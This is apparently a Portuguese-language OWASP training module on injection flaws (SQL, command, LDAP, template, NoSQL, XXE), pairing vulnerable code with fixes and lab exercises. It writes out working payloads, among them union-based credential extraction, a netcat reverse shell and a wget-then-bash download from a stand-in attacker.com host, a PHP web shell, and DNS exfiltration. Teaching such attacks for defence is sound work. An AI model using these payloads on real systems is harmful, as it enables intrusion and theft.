# A03:2021 - Injection (Injeção)

## 📋 Índice
- [O que é?](#o-que-é)
- [Por que é perigoso?](#por-que-é-perigoso)
- [Tipos de Injection](#tipos-de-injection)
- [SQL Injection](#sql-injection)
- [Command Injection](#command-injection)
- [Outros Tipos](#outros-tipos)
- [Como Explorar](#como-explorar)
- [Como Prevenir](#como-prevenir)
- [Laboratório Prático](#laboratório-prático)

## O que é?

**Injection** ocorre quando dados não confiáveis (fornecidos pelo usuário) são enviados para um interpretador como parte de um comando ou consulta. O atacante pode "injetar" código malicioso que será executado pelo sistema.

### Conceito Simples

Imagine que você pede para alguém buscar um livro na biblioteca e diz:
- "Traga o livro chamado **Harry Potter**"

Mas o atacante responde:
- "Traga o livro chamado **Harry Potter; e depois queime todos os livros**"

Se não houver validação, o sistema pode executar ambos os comandos!

### Tipos Mais Comuns

- **SQL Injection** - Injeção em consultas SQL
- **Command Injection** - Injeção de comandos do sistema
- **LDAP Injection** - Injeção em consultas LDAP
- **XPath Injection** - Injeção em consultas XML
- **Template Injection** - Injeção em templates
- **NoSQL Injection** - Injeção em bancos NoSQL

## Por que é perigoso?

**Impactos Possíveis:**
- 🔴 Acesso completo ao banco de dados
- 🔴 Roubo de dados sensíveis
- 🔴 Modificação ou exclusão de dados
- 🔴 Bypass de autenticação
- 🔴 Execução de comandos no servidor
- 🔴 Comprometimento total do sistema
- 🔴 Acesso a arquivos do sistema

## SQL Injection

### O que é SQL Injection?

Ocorre quando entrada do usuário é inserida diretamente em uma consulta SQL sem validação ou sanitização adequada.

### Exemplo Básico

**Código Vulnerável:**
```python
# ❌ VULNERÁVEL
username = input("Username: ")
password = input("Password: ")

query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
result = db.execute(query)
```

**Ataque:**
```
Username: admin' OR '1'='1
Password: qualquer_coisa

Query resultante:
SELECT * FROM users WHERE username='admin' OR '1'='1' AND password='qualquer_coisa'
                                           ↑ Sempre verdadeiro!
```

### Tipos de SQL Injection

#### 1. In-Band SQLi (Clássico)

Dados são retornados na mesma conexão/resposta.

**a) Error-Based SQLi**

Usa mensagens de erro do banco para extrair informações.

```sql
-- Entrada maliciosa
' OR 1=1 UNION SELECT NULL, table_name FROM information_schema.tables--

-- Exploração
' UNION SELECT username, password FROM users--
```

**b) Union-Based SQLi**

Usa UNION para combinar resultados de múltiplas consultas.

```sql
-- Descobrir número de colunas
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--  ← Erro = só tem 2 colunas

-- Extrair dados
' UNION SELECT username, password FROM users--
```

#### 2. Blind SQLi (Cego)

Não há mensagens de erro ou dados visíveis. Usa lógica true/false.

**a) Boolean-Based Blind SQLi**

```python
# Testando caractere por caractere
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a'--
# Resposta diferente = verdadeiro ou falso
```

**b) Time-Based Blind SQLi**

```sql
-- Se verdadeiro, delay de 5 segundos
' AND IF(1=1, SLEEP(5), 0)--

-- Extraindo dados
' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a', SLEEP(5), 0)--
```

#### 3. Out-of-Band SQLi

Dados são enviados através de outro canal (DNS, HTTP).

```sql
-- Exfiltração via DNS (SQL Server)
'; EXEC xp_dirtree '\\'+( SELECT password FROM users WHERE id=1)+'.attacker.com\share'--
```

### Exemplos Práticos de SQL Injection

#### Exemplo 1: Login Bypass

**Código Vulnerável (Python/Flask):**
```python
from flask import Flask, request
import sqlite3

app = Flask(__name__)

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']
    
    # ❌ VULNERÁVEL: Concatenação de strings
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    
    conn = sqlite3.connect('database.db')
    user = conn.execute(query).fetchone()
    
    if user:
        return "Login bem-sucedido!"
    return "Credenciais inválidas"
```

**Ataques Possíveis:**
```
1. Bypass de autenticação:
   Username: admin' OR '1'='1'--
   Password: qualquer

2. Bypass alternativo:
   Username: admin'--
   Password: qualquer

3. Sempre verdadeiro:
   Username: ' OR 1=1--
   Password: qualquer
```

**Código SEGURO (com parametrização):**
```python
@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']
    
    # ✅ SEGURO: Prepared statements com placeholders
    query = "SELECT * FROM users WHERE username=? AND password=?"
    
    conn = sqlite3.connect('database.db')
    user = conn.execute(query, (username, password)).fetchone()
    
    if user:
        return "Login bem-sucedido!"
    return "Credenciais inválidas"
```

#### Exemplo 2: Extração de Dados

**Código Vulnerável (PHP):**
```php
<?php
// ❌ VULNERÁVEL
$id = $_GET['id'];
$query = "SELECT * FROM products WHERE id = $id";
$result = mysqli_query($conn, $query);
?>
```

**Ataque - Descobrindo estrutura:**
```sql
-- 1. Testar vulnerabilidade
/produto?id=1' OR '1'='1

-- 2. Descobrir número de colunas
/produto?id=1 ORDER BY 1--
/produto?id=1 ORDER BY 2--
/produto?id=1 ORDER BY 3--  ← Erro aqui? Então tem 2 colunas

-- 3. Encontrar coluna visível
/produto?id=-1 UNION SELECT 1,2--

-- 4. Extrair nome do banco
/produto?id=-1 UNION SELECT 1,database()--

-- 5. Listar tabelas
/produto?id=-1 UNION SELECT 1,table_name FROM information_schema.tables--

-- 6. Listar colunas da tabela users
/produto?id=-1 UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name='users'--

-- 7. Extrair dados
/produto?id=-1 UNION SELECT username,password FROM users--
```

**Código SEGURO (PHP com PDO):**
```php
<?php
// ✅ SEGURO
$id = $_GET['id'];

// Prepared statement
$stmt = $pdo->prepare("SELECT * FROM products WHERE id = :id");
$stmt->bindParam(':id', $id, PDO::PARAM_INT);
$stmt->execute();
$result = $stmt->fetch();
?>
```

#### Exemplo 3: Modificação de Dados

**Código Vulnerável (Node.js):**
```javascript
// ❌ VULNERÁVEL
app.post('/update-email', (req, res) => {
    const userId = req.body.userId;
    const newEmail = req.body.email;
    
    const query = `UPDATE users SET email='${newEmail}' WHERE id=${userId}`;
    
    db.query(query, (err, result) => {
        res.json({ success: true });
    });
});
```

**Ataque:**
```javascript
// Payload malicioso
{
    "userId": 1,
    "email": "hack@evil.com', role='admin' WHERE id=1--"
}

// Query resultante:
UPDATE users SET email='hack@evil.com', role='admin' WHERE id=1--' WHERE id=1

// Resultado: Email atualizado E role modificado para admin!
```

**Código SEGURO (Node.js com parametrização):**
```javascript
// ✅ SEGURO
app.post('/update-email', (req, res) => {
    const userId = req.body.userId;
    const newEmail = req.body.email;
    
    // Prepared statement
    const query = 'UPDATE users SET email=? WHERE id=?';
    
    db.query(query, [newEmail, userId], (err, result) => {
        res.json({ success: true });
    });
});
```

## Command Injection

### O que é?

Execução de comandos do sistema operacional através de entrada não sanitizada.

### Exemplo Básico

**Código Vulnerável (Python):**
```python
import os

# ❌ VULNERÁVEL
def ping_host(ip):
    command = f"ping -c 4 {ip}"
    os.system(command)

# Uso normal:
ping_host("8.8.8.8")

# Ataque:
ping_host("8.8.8.8; cat /etc/passwd")
# Executa: ping -c 4 8.8.8.8; cat /etc/passwd
```

### Caracteres Perigosos

```bash
;   # Separador de comandos
&   # Execução em background
|   # Pipe
&&  # AND lógico
||  # OR lógico
`   # Command substitution
$() # Command substitution
>   # Redirecionamento
<   # Redirecionamento
```

### Exemplos Práticos

#### Exemplo 1: Command Injection em Ping

**Código Vulnerável (PHP):**
```php
<?php
// ❌ VULNERÁVEL
$ip = $_GET['ip'];
$output = shell_exec("ping -c 4 " . $ip);
echo "<pre>$output</pre>";
?>
```

**Ataques:**
```bash
# 1. Listar arquivos
?ip=8.8.8.8; ls -la

# 2. Ler arquivo sensível
?ip=8.8.8.8; cat /etc/passwd

# 3. Criar backdoor
?ip=8.8.8.8; echo '<?php system($_GET["cmd"]); ?>' > shell.php

# 4. Reverse shell
?ip=8.8.8.8; nc -e /bin/bash attacker.com 4444
```

**Código SEGURO:**
```php
<?php
// ✅ SEGURO
$ip = $_GET['ip'];

// 1. Validar formato de IP
if (!filter_var($ip, FILTER_VALIDATE_IP)) {
    die("IP inválido");
}

// 2. Usar escapeshellarg()
$safe_ip = escapeshellarg($ip);
$output = shell_exec("ping -c 4 " . $safe_ip);
echo "<pre>$output</pre>";
?>
```

**Melhor Solução (evitar shell):**
```python
# ✅ MAIS SEGURO: Usar bibliotecas específicas
import subprocess

def ping_host(ip):
    # Validar formato
    import ipaddress
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        return "IP inválido"
    
    # Usar subprocess com lista (sem shell)
    result = subprocess.run(
        ['ping', '-c', '4', ip],
        capture_output=True,
        text=True,
        timeout=10
    )
    return result.stdout
```

#### Exemplo 2: Command Injection em Upload

**Código Vulnerável (Node.js):**
```javascript
// ❌ VULNERÁVEL
const { exec } = require('child_process');

app.post('/convert-image', (req, res) => {
    const filename = req.body.filename;
    
    // Converte imagem usando ImageMagick
    exec(`convert ${filename} output.jpg`, (error, stdout, stderr) => {
        res.send('Convertido!');
    });
});
```

**Ataque:**
```javascript
// Payload
{
    "filename": "image.png; wget http://attacker.com/malware.sh -O /tmp/m.sh; bash /tmp/m.sh"
}
```

**Código SEGURO:**
```javascript
// ✅ SEGURO
const { execFile } = require('child_process');
const path = require('path');

app.post('/convert-image', (req, res) => {
    const filename = req.body.filename;
    
    // 1. Validar nome do arquivo
    const safeName = path.basename(filename);
    
    // 2. Validar extensão
    const ext = path.extname(safeName).toLowerCase();
    if (!['.png', '.jpg', '.jpeg'].includes(ext)) {
        return res.status(400).send('Tipo de arquivo inválido');
    }
    
    // 3. Usar execFile com array (sem shell)
    execFile('convert', [safeName, 'output.jpg'], (error, stdout, stderr) => {
        if (error) {
            return res.status(500).send('Erro na conversão');
        }
        res.send('Convertido!');
    });
});
```

## Outros Tipos de Injection

### 1. LDAP Injection

```python
# ❌ VULNERÁVEL
username = input("Username: ")
filter = f"(&(uid={username})(userPassword=*))"

# Ataque:
# Username: *)(uid=*))(|(uid=*
# Filter resultante: (&(uid=*)(uid=*))(|(uid=*)(userPassword=*))
```

### 2. Template Injection (SSTI)

**Código Vulnerável (Jinja2/Flask):**
```python
from flask import Flask, request, render_template_string

@app.route('/greet')
def greet():
    name = request.args.get('name', '')
    # ❌ VULNERÁVEL
    template = f"<h1>Hello {name}!</h1>"
    return render_template_string(template)

# Ataque:
# /greet?name={{7*7}}  → Retorna: Hello 49!
# /greet?name={{config}}  → Expõe configurações
# /greet?name={{''.__class__.__mro__[1].__subclasses__()}}  → RCE!
```

### 3. NoSQL Injection (MongoDB)

**Código Vulnerável (Node.js/MongoDB):**
```javascript
// ❌ VULNERÁVEL
app.post('/login', (req, res) => {
    const username = req.body.username;
    const password = req.body.password;
    
    User.findOne({
        username: username,
        password: password
    }, (err, user) => {
        if (user) res.send('Login OK');
    });
});
```

**Ataque:**
```json
{
    "username": {"$ne": null},
    "password": {"$ne": null}
}
// Retorna primeiro usuário onde username e password não são null!
```

**Código SEGURO:**
```javascript
// ✅ SEGURO
app.post('/login', (req, res) => {
    // Garantir que são strings
    const username = String(req.body.username);
    const password = String(req.body.password);
    
    User.findOne({
        username: username,
        password: password
    }, (err, user) => {
        if (user) res.send('Login OK');
    });
});
```

### 4. XML Injection (XXE)

**Código Vulnerável (Python):**
```python
import xml.etree.ElementTree as ET

# ❌ VULNERÁVEL
def parse_xml(xml_data):
    tree = ET.fromstring(xml_data)
    return tree.find('name').text
```

**Ataque (XXE - XML External Entity):**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
</user>
```

**Código SEGURO:**
```python
import defusedxml.ElementTree as ET

# ✅ SEGURO
def parse_xml(xml_data):
    tree = ET.fromstring(xml_data)
    return tree.find('name').text
```

## Como Explorar

### 🛠️ Ferramentas

1. **SQLMap** - Automação de SQL Injection
```bash
# Testar URL
sqlmap -u "http://site.com/produto?id=1" --dbs

# Dump de banco específico
sqlmap -u "http://site.com/produto?id=1" -D database_name --dump

# Testar POST
sqlmap -u "http://site.com/login" --data="username=test&password=test"
```

2. **Burp Suite** - Teste manual
```
1. Interceptar requisição
2. Enviar para Repeater
3. Adicionar payloads de injection
4. Analisar respostas
```

3. **Commix** - Command Injection
```bash
# Testar command injection
commix -u "http://site.com/ping.php?ip=127.0.0.1"
```

### 📝 Metodologia de Teste

#### Passo 1: Identificar Pontos de Entrada

- Campos de formulário
- Parâmetros de URL
- Headers HTTP
- Cookies
- APIs

#### Passo 2: Testar Caracteres Especiais

```
'       (aspas simples)
"       (aspas duplas)
;       (ponto-e-vírgula)
--      (comentário SQL)
#       (comentário SQL)
/*      (comentário SQL)
*/
|       (pipe)
&       (and)
`       (backtick)
$()     (command substitution)
```

#### Passo 3: Payloads de Teste

**SQL Injection:**
```sql
'
''
' OR '1'='1
' OR 1=1--
admin'--
' UNION SELECT NULL--
' AND 1=2--
```

**Command Injection:**
```bash
; ls
| ls
& ls
&& ls
`ls`
$(ls)
```

#### Passo 4: Confirmar Vulnerabilidade

```sql
-- Time-based (confirma mesmo sem output visível)
' AND SLEEP(5)--

-- Error-based
' AND 1=CONVERT(int, (SELECT @@version))--

-- Union-based
' UNION SELECT NULL,NULL--
```

## Como Prevenir

### ✅ Melhores Práticas

#### 1. Usar Prepared Statements (SEMPRE!)

**Python (SQLite):**
```python
# ✅ CORRETO
cursor.execute("SELECT * FROM users WHERE username=? AND password=?", (username, password))
```

**PHP (PDO):**
```php
// ✅ CORRETO
$stmt = $pdo->prepare("SELECT * FROM users WHERE username=:user AND password=:pass");
$stmt->execute(['user' => $username, 'pass' => $password]);
```

**Node.js (MySQL):**
```javascript
// ✅ CORRETO
connection.query('SELECT * FROM users WHERE username=? AND password=?', [username, password]);
```

**Java (JDBC):**
```java
// ✅ CORRETO
PreparedStatement stmt = conn.prepareStatement("SELECT * FROM users WHERE username=? AND password=?");
stmt.setString(1, username);
stmt.setString(2, password);
```

#### 2. Validar e Sanitizar Entrada

```python
import re

def validar_entrada(valor, tipo):
    if tipo == 'email':
        pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
        if not re.match(pattern, valor):
            raise ValueError("Email inválido")
    
    elif tipo == 'numero':
        if not valor.isdigit():
            raise ValueError("Deve ser número")
    
    elif tipo == 'alfanumerico':
        if not re.match(r'^[a-zA-Z0-9]+$', valor):
            raise ValueError("Apenas letras e números")
    
    return valor
```

#### 3. Princípio do Menor Privilégio

```sql
-- Usuário da aplicação NÃO deve ter privilégios de admin

-- ❌ RUIM: Usuário com todos os privilégios
GRANT ALL PRIVILEGES ON *.* TO 'app_user'@'localhost';

-- ✅ BOM: Apenas os necessários
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app_user'@'localhost';
```

#### 4. WAF (Web Application Firewall)

```nginx
# ModSecurity rules
SecRule ARGS "@rx (union|select|insert|update|delete|drop|create)" \
    "id:1001,phase:2,deny,msg:'SQL Injection Detected'"
```

#### 5. Usar ORMs com Cuidado

```python
# ✅ Django ORM (seguro)
User.objects.filter(username=username, password=password)

# ❌ Raw SQL no Django (pode ser vulnerável)
User.objects.raw(f"SELECT * FROM users WHERE username='{username}'")

# ✅ Raw SQL seguro
User.objects.raw("SELECT * FROM users WHERE username=%s", [username])
```

### Checklist de Prevenção

- [ ] Usa prepared statements/parametrized queries?
- [ ] Valida tipo e formato de dados de entrada?
- [ ] Implementa whitelist de caracteres permitidos?
- [ ] Escapa caracteres especiais quando necessário?
- [ ] Usa menor privilégio para usuário do banco?
- [ ] Implementa rate limiting?
- [ ] Registra tentativas suspeitas em logs?
- [ ] Usa WAF configurado?
- [ ] Faz code review focado em injection?
- [ ] Tem testes automatizados para injection?

## Laboratório Prático

### 🧪 Exercício 1: SQL Injection Básico

Use DVWA (Damn Vulnerable Web Application):

```bash
# 1. Instalar DVWA
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa

# 2. Acessar: http://localhost
# Login: admin/password

# 3. Ir para SQL Injection (nível Low)

# 4. Testar payloads:
1' OR '1'='1
1' OR 1=1--
1' UNION SELECT NULL, NULL--
1' UNION SELECT user, password FROM users--
```

### 🧪 Exercício 2: Command Injection

Crie uma aplicação vulnerável e explore:

```python
# app_vulneravel.py
from flask import Flask, request
import os

app = Flask(__name__)

@app.route('/ping')
def ping():
    ip = request.args.get('ip', '127.0.0.1')
    # VULNERÁVEL!
    result = os.popen(f'ping -c 1 {ip}').read()
    return f'<pre>{result}</pre>'

# Teste:
# /ping?ip=8.8.8.8; ls -la
# /ping?ip=8.8.8.8; cat /etc/passwd
```

**Tarefa:** Corrija esta aplicação!

### 🧪 Exercício 3: SQLMap Prático

```bash
# 1. Encontre um site de teste (ou use DVWA)

# 2. Testar SQL Injection
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="security=low; PHPSESSID=seu_cookie"

# 3. Listar bancos de dados
sqlmap ... --dbs

# 4. Listar tabelas
sqlmap ... -D dvwa --tables

# 5. Dump da tabela users
sqlmap ... -D dvwa -T users --dump
```

### 🧪 Exercício 4: Corrigir Código Vulnerável

Encontre e corrija as vulnerabilidades:

```python
# Exercício: Corrija este código

def buscar_produto(nome):
    query = f"SELECT * FROM produtos WHERE nome LIKE '%{nome}%'"
    return db.execute(query)

def executar_backup(filename):
    os.system(f"tar -czf backup.tar.gz {filename}")

def processar_xml(xml_data):
    import xml.etree.ElementTree as ET
    tree = ET.fromstring(xml_data)
    return tree

def login(data):
    username = data['username']
    password = data['password']
    query = "SELECT * FROM users WHERE username='%s' AND password='%s'" % (username, password)
    return db.execute(query)
```

## 📚 Recursos Adicionais

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [PortSwigger SQL Injection](https://portswigger.net/web-security/sql-injection)
- [SQLMap Documentation](https://github.com/sqlmapproject/sqlmap/wiki)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

## 🎯 Resumo

**Lembre-se:**
- NUNCA concatene strings para criar queries
- SEMPRE use prepared statements
- Valide e sanitize todas as entradas
- Use whitelist, não blacklist
- Implemente o princípio do menor privilégio
- Escape comandos do shell ou evite usá-los
- Use bibliotecas específicas em vez de comandos
- Faça testes regulares de injection

---

**Anterior:** [A02 - Cryptographic Failures](../02-cryptographic-failures/README.md) | **Próximo:** [A04 - Insecure Design](../04-insecure-design/README.md)

